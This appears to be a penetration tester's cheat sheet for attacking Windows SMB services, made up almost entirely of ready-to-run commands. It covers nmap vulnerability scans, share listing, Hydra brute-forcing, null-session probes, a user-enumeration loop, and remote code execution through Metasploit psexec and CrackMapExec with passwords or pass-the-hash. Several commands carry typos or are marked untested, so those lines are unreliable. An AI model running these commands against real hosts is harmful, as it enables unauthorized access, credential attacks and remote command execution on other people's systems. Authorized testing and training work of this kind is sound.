## SMB Nmap Scans

+ Quick enum: `sudo nmap -sV -p445 --script=smb-enum --script-args=unsafe-1 -T4 <IP>`
+ Vuln: `sudo nmap -sV -p445 --script 'not brute and not dos and smb-*' -vv -d --script-args=unsafe=1 -T4 -oA <subdomain>_smb_vuln <IP>`
+ Scan for vulnerabilities:`nmap --script smb-vuln* -p139,445 <IP>`

## Listing Shares

+ `smbmap -H <IP>`
+ `echo exit | smbclient -L \\\\<IP>`
+ `nmap --script smb-enum-share -p139,445 <IP>`

## Brute Force Attack
Hydra:
`hydra -L <USER_LIST> -P <PASS_LIST> <IP> smb`

## Checking For NULL Sessions
NULL Session Commands:
+ List Shares and Permissions: `smbmap -H <IP>`
+ `rpcclient -U "" -N <IP>` <--- NEEDS TO BE TESTED
+ List Shares: `smbclient -L \\\\<IP>\\<Share Name> -U '' -N`
+ `crackmapexec smb <IP> -u '' -p ''` <--- NEEDS TO BE TESTED

## Authenticated Enumeration
Full scan:
`enum4linux -a <IP>`

User Enumeration:
Enum4Linux: `enum4linux <IP>`

Bash Script for user enumeration:
``` bash
for u in $(cat users.txt);
	do rpcclient -U "" <IP> -N --comand="lookupname $u";
done | grep "User: 1"
```
## Mount Shares
Mount Shares with smbclient: `smbclient \\\\<IP>\\<sharename>`

Mount share with cifs-utils:
``` bash
# Make mount directory
mkdir /mnt/<mount_point>
mount -t cifs \\\\<IP>\\<share> /mnt/<mount_point>
# Navigate to folder
cd /mnt/<mount_point> && ls -als
```
## RCE With Authenticated SMB
RCE can be achieved with known credentials or hash:
+ `msfconsole -q -x "use windows/smb/psexec;set RHOSTS <IP>; set SMBDomain <DOMAIN, I.e. WORKGROUP>;set SMBUser <username>; set SMBPass <password>; run"`
+ `msfconsole -q -x "use windows/smb/psexec;set RHOSTS <IP>; set SMBDomain <DOMAIN>;set SMBUser <username>; set SMBPass <password>; run"`
+ `crackmapexec smb -u <username> -p <password> -x <CMD> <IP>`
+ `crackmapexec smb -u <username> -H <hash> -x '<CMD>' <IP>`

Supported hash formats for CrackMapExec:
+ `LMHash:NTHASH`
+ `NTHASH`




